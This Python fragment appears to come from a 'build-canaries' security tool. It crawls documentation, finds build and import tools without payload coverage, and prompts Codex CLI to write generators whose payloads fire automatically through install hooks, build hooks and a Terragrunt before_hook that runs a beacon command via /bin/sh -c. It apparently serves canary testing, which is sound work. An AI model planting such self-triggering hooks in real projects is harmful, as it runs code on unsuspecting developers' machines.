) -> dict[str, str | None]:
    """Use Codex CLI to generate payload generators for multiple targets.

    Batches up to 3 tools per Codex invocation for efficiency.

    Args:
        tools: List of tool and import surface names to generate payloads for.
        doc_context: Documentation context about the tools.
        debug: If True, print Codex generation command output snippets.

    Returns:
        Dict mapping tool name to generated file path (or None if failed).
    """
    project_root = Path(__file__).parent.parent
    generators_dir = Path(__file__).parent / "generators"
    results: dict[str, str | None] = {}

    # Process in batches of 3
    batch_size = 3
    for i in range(0, len(tools), batch_size):
        batch = tools[i : i + batch_size]
        print(f"\n[discover] Generating payloads for: {', '.join(batch)}")

        # Build file paths for this batch
        tool_files = {}
        for tool in batch:
            safe_name = _safe_filename(tool)
            tool_files[tool] = generators_dir / f"{safe_name}.py"

        # Build prompt for batch
        tools_section = "\n".join(
            f"  - {tool}: create at {path}" for tool, path in tool_files.items()
        )

        prompt = f"""Create new payload generators for these targets in the build-canaries project:

{tools_section}

Context from vendor documentation:
{doc_context[:15000]}

Requirements for EACH generator:
1. Look at existing generators in build_canary/generators/ for the pattern to follow
2. Inherit from BaseGenerator, MultiFileGenerator, or SymlinkGenerator
3. Use the @register decorator
4. Define: category, name, description, tags, output_file
5. Implement trigger_command() to describe how the payload triggers
6. Payload must trigger during default/automatic tool execution, or for import surfaces,
   through a standard consumer import command/API (no manual setup beyond using that consumer)
7. Focus on automatic hooks and lookups: post-install scripts, build hooks, config files,
   remote module resolution, registry fetches, and importer/enrichment network requests
8. For format-backed import surfaces, target a real consumer command or import API. Do not
   create a generator that only says the format exists.
9. If the trigger needs a minimal project/module to execute, generate every required file.
   Do not create hook-only payloads that fail before the hook can run.
10. Terragrunt-specific requirement: generate terragrunt.hcl and a minimal main.tf.
    terragrunt.hcl must set terraform_binary = "tofu", define a before_hook for ["plan"],
    execute self.beacon_command through /bin/sh -c, and trigger with terragrunt plan.

After creating each file, add its import to build_canary/generators/__init__.py

        IMPORTANT: Only create a generator if there's a realistic attack vector. If a target has no
automatic execution, fetch, import, or enrichment path, skip it and explain why. Create separate
files for each target."""

        try:
            if debug:
                print(
                    "  [debug] Codex generation prompt: "
                    f"{len(batch)} target(s), {len(doc_context[:15000])} context chars"
                )
            proc = subprocess.run(
                [
                    "codex",
                    "exec",
                    "--cd",
                    str(project_root),
                    "--sandbox",
                    "workspace-write",
                    "--ephemeral",
                    "-",
                ],
                cwd=project_root,
                input=prompt,
                capture_output=True,
                text=True,
                timeout=600,  # Longer timeout for batch
            )

            if proc.returncode != 0:
                print(f"  Codex exited with code {proc.returncode}")
                if proc.stderr:
                    print(f"  stderr: {proc.stderr[:500]}")
            elif debug and proc.stdout:
                print(f"  [debug] Codex stdout: {proc.stdout[:1000]}")

            if debug and proc.stderr and proc.returncode == 0:
                print(f"  [debug] Codex stderr: {proc.stderr[:1000]}")

            # Check which files were created
            for tool, path in tool_files.items():
                if path.exists():
                    results[tool] = str(path)
                    print(f"  Created: {path.name}")
                    if _ensure_generator_import(project_root, path.stem):
                        print(f"  Registered generator import: {path.stem}")
                    for payload_id in _payload_ids_from_generator_file(path):
                        if _append_to_full_noconflicts_preset(project_root, payload_id):
                            print(f"  Added to full-noconflicts: {payload_id}")
                else:
                    results[tool] = None
                    print(f"  Skipped: {tool} (no viable attack vector)")

        except subprocess.TimeoutExpired:
            print(f"  Timeout generating batch: {batch}")
            for tool in batch:
                results[tool] = None
        except Exception as e:
            print(f"  Error generating batch: {e}")
            for tool in batch:
                results[tool] = None

    return results


def discover_and_generate(
    url: str,
    dry_run: bool = False,
    weak_model: Optional[str] = None,
    strong_model: Optional[str] = None,
    max_depth: Optional[int] = None,
    verbose: bool = True,
    debug: bool = False,
) -> dict:
    """Main discovery workflow.

    Args:
        url: Documentation URL to crawl.
        dry_run: If True, only report findings without generating.
        weak_model: Model for extraction. Defaults to gpt-5-mini.
        strong_model: Model for dedup/coverage. Defaults to gpt-5.5.
        max_depth: Maximum crawl depth (None for unlimited, 0 for single page).
        verbose: If True, print progress logs.
        debug: If True, print page-level model evidence notes.

    Returns:
        Dict with discovery results.
    """
    _require_openai_credentials()

    results = {
        "url": url,
        "extracted": [],
        "predicted": [],
        "extracted_sources": {},
        "predicted_sources": {},
        "tools_found": [],  # Combined list for backwards compat
        "existing": [],
        "missing": [],
        "missing_impacts": {},
        "missing_pocs": {},
        "generated": [],
        "failed": [],
    }

    # Fetch docs - returns list of (url, markdown) tuples
    documents = fetch_docs(url, max_depth=max_depth)
    total_chars = sum(len(md) for _, md in documents)
    if verbose:
        print(f"\n[discover] Fetched {len(documents)} pages ({total_chars:,} chars) from {url}")

    # Extract tools from each document in parallel
    if verbose:
        print(f"[discover] Analyzing {len(documents)} documents in parallel...")
    extracted, predicted, extracted_sources, predicted_sources = extract_tools_parallel(
        documents,
        weak_model=weak_model,
        strong_model=strong_model,
        include_sources=True,
        debug=debug,
    )
    results["extracted"] = extracted
    results["predicted"] = predicted
    results["extracted_sources"] = extracted_sources
    results["predicted_sources"] = predicted_sources
    results["tools_found"] = extracted + predicted  # Combined

    if verbose:
        print(f"\n[discover] Direct targets and import surfaces ({len(extracted)}):")
        for tool in extracted:
            print(f"  • {tool} ({_format_sources(extracted_sources.get(tool, []))})")
        print(f"\n[discover] Inferred targets and import surfaces ({len(predicted)}):")
        for tool in predicted:
            print(f"  ◦ {tool} ({_format_sources(predicted_sources.get(tool, []))})")

    # Find gaps (check both extracted and predicted)
    if verbose:
        print("\n[discover] Checking payload coverage...")
    all_tools = list(set(extracted + predicted))
    existing, missing = find_missing_payloads(
        all_tools, strong_model=strong_model, debug=debug
    )
    results["existing"] = existing
    results["missing"] = missing
    results["missing_impacts"] = {tool: describe_missing_payload_impact(tool) for tool in missing}
    results["missing_pocs"] = {tool: describe_missing_payload_poc(tool) for tool in missing}

    if dry_run or not missing:
        return results

    # Generate missing payloads in batches
    if verbose:
        print(f"\n[discover] Generating {len(missing)} missing payloads...")

    # Combine markdown for context (limit to avoid huge prompts)
    combined_markdown = "\n\n---\n\n".join(md for _, md in documents)
    batch_results = generate_payloads_batch(missing, combined_markdown, debug=debug)

    for tool, path in batch_results.items():
        if path:
            results["generated"].append({"tool": tool, "path": path})
        else:
            results["failed"].append(tool)

    return results
